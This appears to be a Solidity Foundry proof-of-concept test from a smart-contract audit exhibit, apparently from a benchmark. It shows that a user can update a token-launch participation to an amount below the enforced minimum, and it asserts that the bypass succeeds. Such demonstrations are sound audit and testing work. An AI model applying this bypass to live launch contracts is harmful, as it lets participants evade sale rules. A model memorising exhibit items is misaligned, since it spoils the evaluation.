// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_128_L08_r2 is ExhibitHarness {
    bytes32 constant NEW_ID = keccak256("newParticipation");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);
        _setupLaunchGroup();
        _setLowPrice();
        _createParticipation();
        _updateBelowMin();
    }

    function _setLowPrice() private {
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true})
        );
    }

    function _createParticipation() private {
        uint256 amount = 1000 * 10 ** launch.tokenDecimals();
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 cost = _getCurrencyAmount(testLaunchGroupId, address(currency), amount);
        vm.startPrank(user1);
        currency.approve(address(launch), cost);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateBelowMin() private {
        uint256 minAmount = 500 * 10 ** launch.tokenDecimals();
        uint256 newAmount = 400 * 10 ** launch.tokenDecimals();
        UpdateParticipationRequest memory ureq = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: NEW_ID,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: newAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory usig = _signRequest(abi.encode(ureq));
        vm.prank(user1);
        launch.updateParticipation(ureq, usig);
        ParticipationInfo memory info = launch.getParticipationInfo(NEW_ID);
        assertLt(info.tokenAmount, minAmount, "min not bypassed");
    }
}
